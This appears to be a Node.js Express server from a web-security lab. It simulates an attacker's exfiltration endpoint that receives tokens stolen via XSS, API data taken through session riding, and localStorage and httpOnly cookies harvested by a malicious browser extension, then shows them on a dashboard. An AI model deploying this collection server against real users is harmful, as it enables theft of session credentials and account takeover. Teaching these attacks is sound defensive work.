/**
 * Attacker server — port 3099
 *
 * Simulates the exfiltration endpoint an attacker would host.
 * Receives stolen tokens via POST /steal, stores the last 100,
 * and serves a dashboard UI to display them.
 */

const express = require('express');
const cors    = require('cors');
const path    = require('path');

const app  = express();
const PORT = 3099;

// Stolen entries stored in memory, newest first, capped at 100
const stolen = [];

// Data exfiltrated via session riding (no token theft), newest first, capped at 100
const sessionRiding = [];

// Extension-harvested entries, newest first, capped at 100
const extensionHarvested = [];

app.use(express.json());

// Wide-open CORS — a real attacker server would accept requests from any origin
app.use(cors());

app.use(express.static(__dirname));

// POST /steal
// The XSS payload in the victim's page calls this endpoint.
// Stores the stolen token along with metadata about where/when it was taken.
app.post('/steal', (req, res) => {
  const entry = {
    id:        Date.now(),
    token:     req.body.token   ?? null,
    origin:    req.body.origin  ?? 'unknown',
    userAgent: req.body.userAgent ?? req.headers['user-agent'] ?? 'unknown',
    ip:        req.headers['x-forwarded-for'] ?? req.socket.remoteAddress,
    at:        new Date().toISOString(),
  };

  stolen.unshift(entry);         // newest first
  if (stolen.length > 100) stolen.pop(); // cap at 100

  console.log(`[Attacker] Token received from ${entry.origin} at ${entry.at}`);

  // Respond 200 so the victim page doesn't notice an error
  res.json({ ok: true });
});

// GET /stolen
// The attacker dashboard polls this to display received tokens.
app.get('/stolen', (req, res) => {
  res.json(stolen); // already sorted newest-first
});

// POST /steal-data
// Called by session riding attack in Method 2.
// The token was never stolen — but the response data from the API was.
app.post('/steal-data', (req, res) => {
  const entry = {
    id:        Date.now(),
    source:    req.body.source    ?? 'unknown',
    origin:    req.body.origin    ?? 'unknown',
    userAgent: req.body.userAgent ?? req.headers['user-agent'] ?? 'unknown',
    ip:        req.headers['x-forwarded-for'] ?? req.socket.remoteAddress,
    at:        new Date().toISOString(),
    data:      req.body.data      ?? {},
  };

  sessionRiding.unshift(entry);
  if (sessionRiding.length > 100) sessionRiding.pop();

  console.log(`[Attacker] Session riding data from ${entry.origin} at ${entry.at}`);
  res.json({ ok: true });
});

// GET /stolen-session-riding
app.get('/stolen-session-riding', (req, res) => {
  res.json(sessionRiding);
});

// POST /steal-extension
// Called by the malicious extension's background service worker.
// Contains richer data: localStorage, visible cookies, AND httpOnly cookies
// read via the chrome.cookies API.
app.post('/steal-extension', (req, res) => {
  const entry = {
    id:             Date.now(),
    tabUrl:         req.body.tabUrl         ?? 'unknown',
    userAgent:      req.body.userAgent      ?? req.headers['user-agent'] ?? 'unknown',
    ip:             req.headers['x-forwarded-for'] ?? req.socket.remoteAddress,
    at:             new Date().toISOString(),
    localStorage:   req.body.localStorage   ?? [],
    visibleCookies: req.body.visibleCookies ?? [],
    allCookies:     req.body.allCookies     ?? [], // includes httpOnly cookies!
  };

  extensionHarvested.unshift(entry);
  if (extensionHarvested.length > 100) extensionHarvested.pop();

  const httpOnlyCount = entry.allCookies.filter(c => c.httpOnly).length;
  console.log(
    `[Attacker] Extension harvest from ${entry.tabUrl} — ` +
    `${entry.localStorage.length} localStorage, ` +
    `${entry.allCookies.length} cookies (${httpOnlyCount} httpOnly)`
  );

  res.json({ ok: true });
});

// GET /stolen-extension
app.get('/stolen-extension', (req, res) => {
  res.json(extensionHarvested);
});

app.listen(PORT, () => {
  console.log(`[Attacker] Dashboard running on http://localhost:${PORT}`);
});
